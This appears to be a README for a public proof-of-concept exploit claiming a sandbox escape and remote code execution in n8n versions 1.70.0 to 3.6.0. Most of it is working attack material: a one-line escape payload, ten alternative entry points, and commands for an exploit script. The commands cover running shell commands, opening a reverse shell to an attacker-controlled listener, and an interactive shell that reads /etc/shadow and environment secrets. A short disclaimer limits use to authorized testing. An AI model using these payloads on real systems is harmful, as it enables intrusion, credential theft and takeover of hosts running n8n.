🔓 n8n VM Sandbox Escape → Remote Code Execution
**Disclosure: This vulnerability was reported to the n8n security team. They reviewed it and responded that it does not qualify as a security vulnerability. Since the vendor does not consider this a security issue, this PoC is being published publicly.**

n8n sandboxes user code with node:vm + constructor freezing. None of it matters. One property access escapes the entire sandbox.

require.constructor('return process')().mainModule.require('child_process').execSync('id')
That's it. One line. Full RCE on the runner host.

Affected: n8n 1.70.0 – 3.6.0 (latest)  

💀 The Escape
  Sandbox (node:vm)                    Host Realm
  +---------------------+              +---------------------+
  |                     |  .constructor |                     |
  |  require -----------+------------->|  Function (host)    |
  |  Buffer  -----------+------------->|                     |
  |  setTimeout --------+------------->|  ('return process') |
  |  TextDecoder -------+------------->|        |            |
  |  ... 14 objects     |              |        v            |
  |                     |              |  process.mainModule |
  |  X frozen Function  |              |  .require('child_   |
  |  X frozen Object    |              |   process')         |
  |  X no eval          |              |  .execSync('whoami')|
  |  X no __proto__     |              |        |            |
  |                     |              |        v            |
  |  "Hardened sandbox" |              |     Game Over       |
  +---------------------+              +---------------------+
Why it works:

n8n injects 14+ host-realm objects into the sandbox (require, Buffer, setTimeout...)
.constructor on any of them → host-realm Function (not the frozen sandbox copy)
Function('return process')() compiles and runs in the host realm
process.mainModule.require('child_process') bypasses the allowlist entirely
Every "protection" in the sandbox is irrelevant — they all guard the wrong realm
🚀 Usage
pip install requests
Single Command
python3 exploit.py --url https://target.com -e user@example.com -p pass --cmd 'id'
Reverse Shell
**Terminal 1**
nc -lvnp 4444

**Terminal 2**
python3 exploit.py --url https://target.com -e user@example.com -p pass \
    --reverse-shell --lhost YOUR_IP --lport 4444
Interactive Shell
python3 exploit.py --url https://target.com -e user@example.com -p pass --interactive
n8n-rce> whoami
runner
n8n-rce> cat /etc/shadow
root:$6$...
n8n-rce> env | grep -i secret
DATABASE_PASSWORD=...
N8N_ENCRYPTION_KEY=...
📸 Example
  ███╗   ██╗ █████╗ ███╗   ██╗    ██████╗  ██████╗███████╗
  ████╗  ██║██╔══██╗████╗  ██║    ██╔══██╗██╔════╝██╔════╝
  ██╔██╗ ██║╚█████╔╝██╔██╗ ██║    ██████╔╝██║     █████╗
  ██║╚██╗██║██╔══██╗██║╚██╗██║    ██╔══██╗██║     ██╔══╝
  ██║ ╚████║╚█████╔╝██║ ╚████║    ██║  ██║╚██████╗███████╗
  ╚═╝  ╚═══╝ ╚════╝ ╚═╝  ╚═══╝    ╚═╝  ╚═╝ ╚═════╝╚══════╝

[*] Target: https://target.com
[+] Target is up
[*] Authenticating...
[+] Authenticated
[*] Executing: id
[+] Workflow: abc123

============================================================
  RCE SUCCESS — VM SANDBOX ESCAPED
============================================================
  Command:   id
  Output:    uid=1000(runner) gid=1000(runner) groups=1000(runner)
  PID:       24
  UID:       1000
  Platform:  linux / x64
  Node:      Node v22.12.0
  CWD:       /home/runner
============================================================
🔎 Entry Points
Any host-realm object works — blocking one doesn't fix it:

require.constructor('return process')()       // ✅
Buffer.constructor('return process')()        // ✅
setTimeout.constructor('return process')()    // ✅
setInterval.constructor('return process')()   // ✅
setImmediate.constructor('return process')()  // ✅
TextDecoder.constructor('return process')()   // ✅
TextEncoder.constructor('return process')()   // ✅
FormData.constructor('return process')()      // ✅
btoa.constructor('return process')()          // ✅
atob.constructor('return process')()          // ✅


⚠️ Disclaimer
This tool is for authorized security testing only. Only use against systems you own or have explicit written permission to test.
